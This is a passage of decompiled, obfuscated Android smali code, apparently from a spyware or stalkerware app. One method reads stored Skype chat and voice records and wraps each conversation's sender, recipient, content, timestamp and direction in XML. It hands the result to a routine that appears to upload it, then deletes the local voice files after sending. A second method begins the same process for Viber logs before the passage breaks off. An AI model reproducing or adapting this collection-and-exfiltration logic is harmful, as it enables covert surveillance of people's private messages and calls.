    .line 636
    .line 637
    sget-boolean v0, Lw/f;->g:Z

    .line 638
    .line 639
    if-eqz v0, :cond_f

    .line 640
    .line 641
    goto :goto_7

    .line 642
    :cond_f
    sput-boolean v12, Lw/f;->g:Z

    .line 643
    .line 644
    const-string v0, ""
    :try_end_7
    .catchall {:try_start_7 .. :try_end_7} :catchall_0

    .line 645
    .line 646
    monitor-exit v8

    .line 647
    return-object v0

    .line 648
    :cond_10
    move-object/from16 v15, v18

    .line 649
    .line 650
    goto :goto_7

    .line 651
    :goto_8
    add-int/lit8 v14, v14, 0x1

    .line 652
    .line 653
    goto/16 :goto_0

    .line 654
    .line 655
    :cond_11
    :try_start_8
    invoke-virtual {v10}, Ljava/util/Vector;->size()I

    .line 656
    .line 657
    .line 658
    move-result v0

    .line 659
    if-lez v0, :cond_12

    .line 660
    .line 661
    sget-boolean v0, Lw/f;->g:Z

    .line 662
    .line 663
    if-eqz v0, :cond_12

    .line 664
    .line 665
    invoke-virtual {v10, v12}, Ljava/util/Vector;->get(I)Ljava/lang/Object;

    .line 666
    .line 667
    .line 668
    move-result-object v0

    .line 669
    check-cast v0, Lj1/u;

    .line 670
    .line 671
    iget-object v0, v0, Lj1/u;->d:Ljava/lang/String;

    .line 672
    .line 673
    invoke-static {v0}, Ln1/f;->Z1(Ljava/lang/String;)V

    .line 674
    .line 675
    .line 676
    :cond_12
    const-string v0, ""
    :try_end_8
    .catchall {:try_start_8 .. :try_end_8} :catchall_0

    .line 677
    .line 678
    monitor-exit v8

    .line 679
    return-object v0

    .line 680
    :goto_9
    monitor-exit v8

    .line 681
    throw v0
.end method

.method public static declared-synchronized s(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Landroid/content/Context;)Ljava/lang/String;
    .locals 16

    .line 1
    move-object/from16 v7, p3

    .line 2
    .line 3
    const-class v8, Lw/f;

    .line 4
    .line 5
    monitor-enter v8

    .line 6
    :try_start_0
    invoke-static/range {p3 .. p3}, Ln1/g;->n0(Landroid/content/Context;)Z

    .line 7
    .line 8
    .line 9
    move-result v0

    .line 10
    if-nez v0, :cond_0

    .line 11
    .line 12
    const-string v0, ""
    :try_end_0
    .catchall {:try_start_0 .. :try_end_0} :catchall_0

    .line 13
    .line 14
    monitor-exit v8

    .line 15
    return-object v0

    .line 16
    :catchall_0
    move-exception v0

    .line 17
    goto/16 :goto_9

    .line 18
    .line 19
    :cond_0
    :try_start_1
    new-instance v0, Ln1/c;

    .line 20
    .line 21
    invoke-direct {v0, v7}, Ln1/c;-><init>(Landroid/content/Context;)V

    .line 22
    .line 23
    .line 24
    const-string v1, ""

    .line 25
    .line 26
    invoke-static/range {p3 .. p3}, Ln1/f;->z0(Landroid/content/Context;)Z

    .line 27
    .line 28
    .line 29
    invoke-static {}, Ln1/f;->x0()Ljava/lang/String;

    .line 30
    .line 31
    .line 32
    move-result-object v2

    .line 33
    const-string v3, "skypelogsV112"

    .line 34
    .line 35
    const-string v4, ""

    .line 36
    .line 37
    invoke-virtual {v0, v3, v2, v4}, Ln1/c;->E(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Ljava/util/Vector;

    .line 38
    .line 39
    .line 40
    move-result-object v9

    .line 41
    invoke-virtual {v9}, Ljava/util/Vector;->size()I

    .line 42
    .line 43
    .line 44
    move-result v10

    .line 45
    if-nez v10, :cond_1

    .line 46
    .line 47
    const-string v0, ""
    :try_end_1
    .catchall {:try_start_1 .. :try_end_1} :catchall_0

    .line 48
    .line 49
    monitor-exit v8

    .line 50
    return-object v0

    .line 51
    :cond_1
    const/4 v11, 0x0

    .line 52
    move-object v3, v1

    .line 53
    move-object v0, v2

    .line 54
    const/4 v12, 0x0

    .line 55
    :goto_0
    :try_start_2
    invoke-virtual {v9}, Ljava/util/Vector;->size()I

    .line 56
    .line 57
    .line 58
    move-result v1

    .line 59
    if-ge v12, v1, :cond_11

    .line 60
    .line 61
    invoke-virtual {v9, v12}, Ljava/util/Vector;->get(I)Ljava/lang/Object;

    .line 62
    .line 63
    .line 64
    move-result-object v1

    .line 65
    move-object v13, v1

    .line 66
    check-cast v13, Lj1/u;

    .line 67
    .line 68
    iget-object v1, v13, Lj1/u;->m:Ljava/lang/String;

    .line 69
    .line 70
    const-string v2, "2"

    .line 71
    .line 72
    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 73
    .line 74
    .line 75
    move-result v1

    .line 76
    if-nez v1, :cond_10

    .line 77
    .line 78
    iget-object v1, v13, Lj1/u;->m:Ljava/lang/String;

    .line 79
    .line 80
    const-string v2, "-1"

    .line 81
    .line 82
    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 83
    .line 84
    .line 85
    move-result v1

    .line 86
    if-eqz v1, :cond_2

    .line 87
    .line 88
    goto/16 :goto_8

    .line 89
    .line 90
    :cond_2
    iget-object v1, v13, Lj1/u;->m:Ljava/lang/String;

    .line 91
    .line 92
    const-string v2, "1"

    .line 93
    .line 94
    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 95
    .line 96
    .line 97
    move-result v1

    .line 98
    if-nez v1, :cond_4

    .line 99
    .line 100
    invoke-virtual {v3}, Ljava/lang/String;->length()I

    .line 101
    .line 102
    .line 103
    move-result v1

    .line 104
    if-lez v1, :cond_4

    .line 105
    .line 106
    sget-object v4, Ll/e;->o:Ljava/lang/String;

    .line 107
    .line 108
    new-instance v1, Ljava/lang/StringBuilder;

    .line 109
    .line 110
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 111
    .line 112
    .line 113
    const-string v2, " Skype "

    .line 114
    .line 115
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 116
    .line 117
    .line 118
    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 119
    .line 120
    .line 121
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 122
    .line 123
    .line 124
    move-result-object v5

    .line 125
    const-string v6, "1"

    .line 126
    .line 127
    move-object/from16 v1, p3

    .line 128
    .line 129
    move-object/from16 v2, p2

    .line 130
    .line 131
    invoke-static/range {v1 .. v6}, Lw/f;->X(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 132
    .line 133
    .line 134
    move-result v1

    .line 135
    sput-boolean v1, Lw/f;->g:Z

    .line 136
    .line 137
    const-string v3, ""

    .line 138
    .line 139
    sget-boolean v1, Lw/f;->g:Z

    .line 140
    .line 141
    if-eqz v1, :cond_3

    .line 142
    .line 143
    goto :goto_1

    .line 144
    :cond_3
    sput-boolean v11, Lw/f;->g:Z

    .line 145
    .line 146
    const-string v0, ""
    :try_end_2
    .catchall {:try_start_2 .. :try_end_2} :catchall_0

    .line 147
    .line 148
    monitor-exit v8

    .line 149
    return-object v0

    .line 150
    :cond_4
    :goto_1
    :try_start_3
    new-instance v1, Ljava/lang/StringBuilder;

    .line 151
    .line 152
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 153
    .line 154
    .line 155
    const-string v2, "<Conversation><GroupChat>"

    .line 156
    .line 157
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 158
    .line 159
    .line 160
    iget-object v2, v13, Lj1/u;->n:Ljava/lang/String;

    .line 161
    .line 162
    invoke-static {v2}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 163
    .line 164
    .line 165
    move-result-object v2

    .line 166
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 167
    .line 168
    .line 169
    const-string v2, "</GroupChat><Sender>"

    .line 170
    .line 171
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 172
    .line 173
    .line 174
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 175
    .line 176
    .line 177
    move-result-object v1

    .line 178
    new-instance v2, Ljava/lang/StringBuilder;

    .line 179
    .line 180
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 181
    .line 182
    .line 183
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 184
    .line 185
    .line 186
    iget-object v1, v13, Lj1/u;->b:Ljava/lang/String;

    .line 187
    .line 188
    invoke-static {v1}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 189
    .line 190
    .line 191
    move-result-object v1

    .line 192
    invoke-static {v1}, Lj1/t;->o(Ljava/lang/String;)Ljava/lang/String;

    .line 193
    .line 194
    .line 195
    move-result-object v1

    .line 196
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 197
    .line 198
    .line 199
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 200
    .line 201
    .line 202
    move-result-object v1

    .line 203
    new-instance v2, Ljava/lang/StringBuilder;

    .line 204
    .line 205
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 206
    .line 207
    .line 208
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 209
    .line 210
    .line 211
    const-string v1, "</Sender><Recipient>"

    .line 212
    .line 213
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 214
    .line 215
    .line 216
    iget-object v1, v13, Lj1/u;->k:Ljava/lang/String;

    .line 217
    .line 218
    invoke-static {v1}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 219
    .line 220
    .line 221
    move-result-object v1

    .line 222
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 223
    .line 224
    .line 225
    const-string v1, "</Recipient><Content>"

    .line 226
    .line 227
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 228
    .line 229
    .line 230
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 231
    .line 232
    .line 233
    move-result-object v1

    .line 234
    iget-object v2, v13, Lj1/u;->m:Ljava/lang/String;

    .line 235
    .line 236
    const-string v4, "1"

    .line 237
    .line 238
    invoke-virtual {v2, v4}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 239
    .line 240
    .line 241
    move-result v2

    .line 242
    if-nez v2, :cond_6

    .line 243
    .line 244
    iget-object v2, v13, Lj1/u;->c:Ljava/lang/String;

    .line 245
    .line 246
    invoke-static {v7, v2}, Lw/f;->V(Landroid/content/Context;Ljava/lang/String;)Ljava/lang/String;

    .line 247
    .line 248
    .line 249
    move-result-object v2

    .line 250
    if-nez v2, :cond_5

    .line 251
    .line 252
    goto/16 :goto_8

    .line 253
    .line 254
    :cond_5
    new-instance v4, Ljava/lang/StringBuilder;

    .line 255
    .line 256
    invoke-direct {v4}, Ljava/lang/StringBuilder;-><init>()V

    .line 257
    .line 258
    .line 259
    invoke-virtual {v4, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 260
    .line 261
    .line 262
    invoke-virtual {v4, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 263
    .line 264
    .line 265
    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 266
    .line 267
    .line 268
    move-result-object v1

    .line 269
    goto :goto_2

    .line 270
    :cond_6
    new-instance v2, Ljava/lang/StringBuilder;

    .line 271
    .line 272
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 273
    .line 274
    .line 275
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 276
    .line 277
    .line 278
    iget-object v1, v13, Lj1/u;->c:Ljava/lang/String;

    .line 279
    .line 280
    invoke-static {v1}, Lj1/t;->k(Ljava/lang/String;)Ljava/lang/String;

    .line 281
    .line 282
    .line 283
    move-result-object v1

    .line 284
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 285
    .line 286
    .line 287
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 288
    .line 289
    .line 290
    move-result-object v1

    .line 291
    :goto_2
    new-instance v2, Ljava/lang/StringBuilder;

    .line 292
    .line 293
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 294
    .line 295
    .line 296
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 297
    .line 298
    .line 299
    const-string v1, "</Content><TimeStamp>"

    .line 300
    .line 301
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 302
    .line 303
    .line 304
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 305
    .line 306
    .line 307
    move-result-object v1

    .line 308
    iget-object v2, v13, Lj1/u;->d:Ljava/lang/String;

    .line 309
    .line 310
    const-string v4, ""

    .line 311
    .line 312
    invoke-virtual {v2, v4}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 313
    .line 314
    .line 315
    move-result v2

    .line 316
    if-eqz v2, :cond_7

    .line 317
    .line 318
    :goto_3
    move-object v14, v0

    .line 319
    goto :goto_4

    .line 320
    :cond_7
    iget-object v0, v13, Lj1/u;->d:Ljava/lang/String;

    .line 321
    .line 322
    new-instance v2, Ljava/lang/StringBuilder;

    .line 323
    .line 324
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 325
    .line 326
    .line 327
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 328
    .line 329
    .line 330
    const-string v1, ""

    .line 331
    .line 332
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 333
    .line 334
    .line 335
    iget-object v1, v13, Lj1/u;->d:Ljava/lang/String;

    .line 336
    .line 337
    invoke-static {v1}, Ljava/lang/Long;->valueOf(Ljava/lang/String;)Ljava/lang/Long;

    .line 338
    .line 339
    .line 340
    move-result-object v1

    .line 341
    invoke-virtual {v1}, Ljava/lang/Long;->longValue()J

    .line 342
    .line 343
    .line 344
    move-result-wide v4

    .line 345
    long-to-double v4, v4

    .line 346
    const-wide v14, 0x3f50624dd2f1a9fcL    # 0.001

    .line 347
    .line 348
    .line 349
    .line 350
    .line 351
    mul-double v4, v4, v14

    .line 352
    .line 353
    double-to-long v4, v4

    .line 354
    invoke-virtual {v2, v4, v5}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    .line 355
    .line 356
    .line 357
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 358
    .line 359
    .line 360
    move-result-object v1

    .line 361
    goto :goto_3

    .line 362
    :goto_4
    new-instance v0, Ljava/lang/StringBuilder;

    .line 363
    .line 364
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    .line 365
    .line 366
    .line 367
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 368
    .line 369
    .line 370
    const-string v1, "</TimeStamp><Flag>"

    .line 371
    .line 372
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 373
    .line 374
    .line 375
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 376
    .line 377
    .line 378
    move-result-object v0

    .line 379
    new-instance v1, Ljava/lang/StringBuilder;

    .line 380
    .line 381
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 382
    .line 383
    .line 384
    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 385
    .line 386
    .line 387
    iget-object v0, v13, Lj1/u;->a:Ljava/lang/String;

    .line 388
    .line 389
    const-string v2, "Incoming"

    .line 390
    .line 391
    invoke-virtual {v0, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 392
    .line 393
    .line 394
    move-result v0

    .line 395
    xor-int/lit8 v0, v0, 0x1

    .line 396
    .line 397
    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    .line 398
    .line 399
    .line 400
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 401
    .line 402
    .line 403
    move-result-object v0

    .line 404
    new-instance v1, Ljava/lang/StringBuilder;

    .line 405
    .line 406
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 407
    .line 408
    .line 409
    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 410
    .line 411
    .line 412
    const-string v0, "</Flag><AppName>3</AppName></Conversation>"

    .line 413
    .line 414
    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 415
    .line 416
    .line 417
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 418
    .line 419
    .line 420
    move-result-object v0

    .line 421
    new-instance v1, Ljava/lang/StringBuilder;

    .line 422
    .line 423
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 424
    .line 425
    .line 426
    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 427
    .line 428
    .line 429
    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 430
    .line 431
    .line 432
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 433
    .line 434
    .line 435
    move-result-object v3

    .line 436
    iget-object v0, v13, Lj1/u;->m:Ljava/lang/String;

    .line 437
    .line 438
    const-string v1, "1"

    .line 439
    .line 440
    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 441
    .line 442
    .line 443
    move-result v0

    .line 444
    if-nez v0, :cond_9

    .line 445
    .line 446
    invoke-virtual {v3}, Ljava/lang/String;->length()I

    .line 447
    .line 448
    .line 449
    move-result v0

    .line 450
    if-lez v0, :cond_9

    .line 451
    .line 452
    sget-object v4, Ll/e;->o:Ljava/lang/String;

    .line 453
    .line 454
    new-instance v0, Ljava/lang/StringBuilder;

    .line 455
    .line 456
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    .line 457
    .line 458
    .line 459
    const-string v1, " Skype "

    .line 460
    .line 461
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 462
    .line 463
    .line 464
    invoke-virtual {v0, v14}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 465
    .line 466
    .line 467
    const-string v1, "voice\n"

    .line 468
    .line 469
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 470
    .line 471
    .line 472
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 473
    .line 474
    .line 475
    move-result-object v5

    .line 476
    iget-object v6, v13, Lj1/u;->m:Ljava/lang/String;

    .line 477
    .line 478
    move-object/from16 v1, p3

    .line 479
    .line 480
    move-object/from16 v2, p2

    .line 481
    .line 482
    invoke-static/range {v1 .. v6}, Lw/f;->X(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 483
    .line 484
    .line 485
    move-result v0

    .line 486
    sput-boolean v0, Lw/f;->g:Z

    .line 487
    .line 488
    const-string v1, ""

    .line 489
    .line 490
    sget-boolean v0, Lw/f;->g:Z
    :try_end_3
    .catchall {:try_start_3 .. :try_end_3} :catchall_0

    .line 491
    .line 492
    if-eqz v0, :cond_8

    .line 493
    .line 494
    :try_start_4
    new-instance v0, Ljava/io/File;

    .line 495
    .line 496
    iget-object v2, v13, Lj1/u;->c:Ljava/lang/String;

    .line 497
    .line 498
    invoke-direct {v0, v2}, Ljava/io/File;-><init>(Ljava/lang/String;)V

    .line 499
    .line 500
    .line 501
    invoke-virtual {v0}, Ljava/io/File;->delete()Z
    :try_end_4
    .catch Ljava/lang/Exception; {:try_start_4 .. :try_end_4} :catch_0
    .catchall {:try_start_4 .. :try_end_4} :catchall_0

    .line 502
    .line 503
    .line 504
    goto :goto_5

    .line 505
    :catch_0
    move-exception v0

    .line 506
    :try_start_5
    invoke-virtual {v0}, Ljava/lang/Throwable;->printStackTrace()V

    .line 507
    .line 508
    .line 509
    :goto_5
    move-object v3, v1

    .line 510
    goto :goto_6

    .line 511
    :cond_8
    sput-boolean v11, Lw/f;->g:Z

    .line 512
    .line 513
    const-string v0, ""
    :try_end_5
    .catchall {:try_start_5 .. :try_end_5} :catchall_0

    .line 514
    .line 515
    monitor-exit v8

    .line 516
    return-object v0

    .line 517
    :cond_9
    :goto_6
    :try_start_6
    iget-object v0, v13, Lj1/u;->m:Ljava/lang/String;

    .line 518
    .line 519
    const-string v1, "1"

    .line 520
    .line 521
    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 522
    .line 523
    .line 524
    move-result v0

    .line 525
    if-eqz v0, :cond_a

    .line 526
    .line 527
    if-nez v12, :cond_c

    .line 528
    .line 529
    sget-object v4, Ll/e;->o:Ljava/lang/String;

    .line 530
    .line 531
    new-instance v0, Ljava/lang/StringBuilder;

    .line 532
    .line 533
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    .line 534
    .line 535
    .line 536
    const-string v1, " Skype "

    .line 537
    .line 538
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 539
    .line 540
    .line 541
    invoke-virtual {v0, v14}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 542
    .line 543
    .line 544
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 545
    .line 546
    .line 547
    move-result-object v5

    .line 548
    const-string v6, "1"

    .line 549
    .line 550
    move-object/from16 v1, p3

    .line 551
    .line 552
    move-object/from16 v2, p2

    .line 553
    .line 554
    invoke-static/range {v1 .. v6}, Lw/f;->X(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 555
    .line 556
    .line 557
    move-result v0

    .line 558
    sput-boolean v0, Lw/f;->g:Z

    .line 559
    .line 560
    const-string v3, ""

    .line 561
    .line 562
    sget-boolean v0, Lw/f;->g:Z

    .line 563
    .line 564
    if-eqz v0, :cond_b

    .line 565
    .line 566
    :cond_a
    :goto_7
    move-object v0, v14

    .line 567
    goto :goto_8

    .line 568
    :cond_b
    sput-boolean v11, Lw/f;->g:Z

    .line 569
    .line 570
    const-string v0, ""
    :try_end_6
    .catchall {:try_start_6 .. :try_end_6} :catchall_0

    .line 571
    .line 572
    monitor-exit v8

    .line 573
    return-object v0

    .line 574
    :cond_c
    :try_start_7
    sget-boolean v0, Lw/f;->g:Z

    .line 575
    .line 576
    if-eqz v0, :cond_a

    .line 577
    .line 578
    rem-int/lit8 v0, v12, 0x64

    .line 579
    .line 580
    if-nez v0, :cond_d

    .line 581
    .line 582
    if-lt v12, v10, :cond_e

    .line 583
    .line 584
    :cond_d
    add-int/lit8 v0, v10, -0x1

    .line 585
    .line 586
    if-ne v12, v0, :cond_a

    .line 587
    .line 588
    :cond_e
    sget-object v4, Ll/e;->o:Ljava/lang/String;

    .line 589
    .line 590
    new-instance v0, Ljava/lang/StringBuilder;

    .line 591
    .line 592
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    .line 593
    .line 594
    .line 595
    const-string v1, " Skype "

    .line 596
    .line 597
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 598
    .line 599
    .line 600
    invoke-virtual {v0, v14}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 601
    .line 602
    .line 603
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 604
    .line 605
    .line 606
    move-result-object v5

    .line 607
    const-string v6, "1"

    .line 608
    .line 609
    move-object/from16 v1, p3

    .line 610
    .line 611
    move-object/from16 v2, p2

    .line 612
    .line 613
    invoke-static/range {v1 .. v6}, Lw/f;->X(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Z

    .line 614
    .line 615
    .line 616
    move-result v0

    .line 617
    sput-boolean v0, Lw/f;->g:Z

    .line 618
    .line 619
    const-string v3, ""

    .line 620
    .line 621
    sget-boolean v0, Lw/f;->g:Z

    .line 622
    .line 623
    if-eqz v0, :cond_f

    .line 624
    .line 625
    goto :goto_7

    .line 626
    :cond_f
    sput-boolean v11, Lw/f;->g:Z

    .line 627
    .line 628
    const-string v0, ""
    :try_end_7
    .catchall {:try_start_7 .. :try_end_7} :catchall_0

    .line 629
    .line 630
    monitor-exit v8

    .line 631
    return-object v0

    .line 632
    :cond_10
    :goto_8
    add-int/lit8 v12, v12, 0x1

    .line 633
    .line 634
    goto/16 :goto_0

    .line 635
    .line 636
    :cond_11
    :try_start_8
    invoke-virtual {v9}, Ljava/util/Vector;->size()I

    .line 637
    .line 638
    .line 639
    move-result v0

    .line 640
    if-lez v0, :cond_12

    .line 641
    .line 642
    sget-boolean v0, Lw/f;->g:Z

    .line 643
    .line 644
    if-eqz v0, :cond_12

    .line 645
    .line 646
    invoke-virtual {v9, v11}, Ljava/util/Vector;->get(I)Ljava/lang/Object;

    .line 647
    .line 648
    .line 649
    move-result-object v0

    .line 650
    check-cast v0, Lj1/u;

    .line 651
    .line 652
    iget-object v0, v0, Lj1/u;->d:Ljava/lang/String;

    .line 653
    .line 654
    invoke-static {v0}, Ln1/f;->a2(Ljava/lang/String;)V

    .line 655
    .line 656
    .line 657
    :cond_12
    const-string v0, ""
    :try_end_8
    .catchall {:try_start_8 .. :try_end_8} :catchall_0

    .line 658
    .line 659
    monitor-exit v8

    .line 660
    return-object v0

    .line 661
    :goto_9
    monitor-exit v8

    .line 662
    throw v0
.end method

.method public static declared-synchronized t(Ljava/lang/String;Landroid/content/Context;)Ljava/lang/String;
    .locals 13

    .line 1
    const-class v1, Lw/f;

    .line 2
    .line 3
    monitor-enter v1

    .line 4
    :try_start_0
    invoke-static {p1}, Ln1/f;->z0(Landroid/content/Context;)Z

    .line 5
    .line 6
    .line 7
    move-result v0

    .line 8
    if-nez v0, :cond_0

    .line 9
    .line 10
    const-string v0, ""
    :try_end_0
    .catchall {:try_start_0 .. :try_end_0} :catchall_0

    .line 11
    .line 12
    monitor-exit v1

    .line 13
    return-object v0

    .line 14
    :catchall_0
    move-exception v0

    .line 15
    goto/16 :goto_4

    .line 16
    .line 17
    :cond_0
    :try_start_1
    new-instance v0, Ln1/c;

    .line 18
    .line 19
    invoke-direct {v0, p1}, Ln1/c;-><init>(Landroid/content/Context;)V

    .line 20
    .line 21
    .line 22
    new-instance v2, Ljava/lang/StringBuilder;

    .line 23
    .line 24
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 25
    .line 26
    .line 27
    invoke-static {}, Ln1/f;->y0()Ljava/lang/String;

    .line 28
    .line 29
    .line 30
    move-result-object v3

    .line 31
    const-string v4, "viberlogs"

    .line 32
    .line 33
    const-string v5, ""

    .line 34
    .line 35
    invoke-virtual {v0, v4, v3, v5}, Ln1/c;->E(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)Ljava/util/Vector;

    .line 36
    .line 37
    .line 38
    move-result-object v0

    .line 39
    invoke-virtual {v0}, Ljava/util/Vector;->size()I

    .line 40
    .line 41
    .line 42
    move-result v8

    .line 43
    if-nez v8, :cond_1

    .line 44
    .line 45
    const-string v0, ""
    :try_end_1
    .catchall {:try_start_1 .. :try_end_1} :catchall_0

    .line 46
    .line 47
    monitor-exit v1

    .line 48
    return-object v0

    .line 49
    :cond_1
    const/4 v9, 0x0

    .line 50
    const/4 v10, 0x0

    .line 51
    :goto_0
    :try_start_2
    invoke-virtual {v0}, Ljava/util/Vector;->size()I

    .line 52
    .line 53
    .line 54
    move-result v4

    .line 55
    if-ge v10, v4, :cond_9

    .line 56
    .line 57
    invoke-virtual {v0, v10}, Ljava/util/Vector;->get(I)Ljava/lang/Object;

    .line 58
    .line 59
    .line 60
    move-result-object v4

    .line 61
    check-cast v4, Lj1/u;

    .line 62
    .line 63
    new-instance v5, Ljava/lang/StringBuilder;

    .line 64
